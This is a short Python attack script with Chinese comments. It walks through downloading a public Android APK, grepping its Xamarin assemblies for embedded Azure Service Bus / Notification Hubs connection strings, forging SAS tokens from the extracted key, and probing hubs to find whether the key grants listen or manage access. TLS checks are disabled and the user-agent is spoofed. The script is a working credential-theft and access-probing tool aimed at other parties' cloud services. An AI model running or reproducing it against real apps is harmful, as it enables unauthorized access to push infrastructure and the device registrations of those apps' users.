# ---------------------------------------------------------------------------
# 前置：从客户端包中取出 Azure Notification Hubs / Service Bus 连接串
#   1) 公开可分发的安装包（应用市场/第三方镜像，无需账号）
#      curl -o app.apk '<APK_URL>'          # 记录 size 与 md5 作为取证
#   2) Xamarin/Mono 的凭据在托管程序集里，明文可读（未加固/未混淆）
#      unzip -o -q app.apk 'assemblies/*' -d apk_x/
#      strings -a -e l apk_x/assemblies/*.Core.Services.dll | grep -a 'Endpoint=sb://'
#      strings -a -e l apk_x/assemblies/*.Core.Services.dll | grep -a -i 'notification-hub'
#   3) 连接串格式：
#      Endpoint=sb://<ns>.servicebus.windows.net/;SharedAccessKeyName=<policy>;SharedAccessKey=<key>
#      policy 名直接决定权限：DefaultListen* -> listen；DefaultFull* -> manage+send
# ---------------------------------------------------------------------------
import hmac, hashlib, base64, urllib.parse, time, sys, requests, urllib3
urllib3.disable_warnings()

def sas(uri, key, keyname, ttl=3600):
    """key = SharedAccessKey 原文（字符串），不是 base64 解码后的字节"""
    se = int(time.time()) + ttl
    sr = urllib.parse.quote_plus(uri)
    sig = base64.b64encode(hmac.new(key.encode(), (sr + "\n" + str(se)).encode(), hashlib.sha256).digest()).decode()
    return f"SharedAccessSignature sr={sr}&sig={urllib.parse.quote_plus(sig)}&se={se}&skn={keyname}"

def probe(ns, key, keyname, hubs):
    base = f"https://{ns}.servicebus.windows.net/"
    for h in hubs:
        url = base + urllib.parse.quote(h) + "/registrations?api-version=2015-01&$top=1"
        hdr = {"Authorization": sas(base + h, key, keyname), "User-Agent": "curl/8.5.0"}
        try:
            r = requests.get(url, headers=hdr, timeout=15, verify=False)
            tag = {403: "HUB EXISTS (listen, no manage)", 401: "invalid key or hub not exist", 200: "LIST OK (manage!)"}.get(r.status_code, "")
            print(r.status_code, h, tag, "::", r.text[:120].replace("\n", " "))
        except Exception as e:
            print("EXC", h, type(e).__name__, str(e)[:80])
        time.sleep(0.6)

if __name__ == "__main__":
    ns, key, keyname = sys.argv[1], sys.argv[2], sys.argv[3]
    probe(ns, key, keyname, sys.argv[4:])